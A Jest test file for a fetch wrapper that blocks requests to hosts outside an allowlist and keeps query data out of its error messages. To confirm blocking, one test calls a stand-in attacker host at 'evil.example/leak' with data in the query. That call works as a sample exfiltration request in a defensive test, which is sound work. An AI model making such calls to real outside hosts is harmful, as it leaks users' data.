describe('installNetworkGuard', () => {
  const realFetch = globalThis.fetch;

  afterEach(() => {
    globalThis.fetch = realFetch;
    jest.resetModules();
  });

  it('rejects disallowed hosts without calling the network and passes allowed ones through', async () => {
    const underlying = jest.fn(async () => new Response('ok'));
    globalThis.fetch = underlying as unknown as typeof fetch;
    const { installNetworkGuard, BlockedRequestError } =
      jest.requireActual<typeof import('./networkGuard')>('./networkGuard');
    installNetworkGuard({ dev: false });

    await expect(fetch('https://analytics.example.com/collect?amount=500')).rejects.toBeInstanceOf(
      BlockedRequestError,
    );
    expect(underlying).not.toHaveBeenCalled();

    await fetch('https://gmail.googleapis.com/gmail/v1/users/me/profile');
    expect(underlying).toHaveBeenCalledTimes(1);
  });

  it('never puts the path or query in the error message', async () => {
    globalThis.fetch = jest.fn() as unknown as typeof fetch;
    const { installNetworkGuard } =
      jest.requireActual<typeof import('./networkGuard')>('./networkGuard');
    installNetworkGuard({ dev: false });
    await expect(fetch('https://evil.example/leak?amount=123456')).rejects.toThrow(
      /^(?!.*123456).*https:\/\/evil\.example/,
    );
  });
});
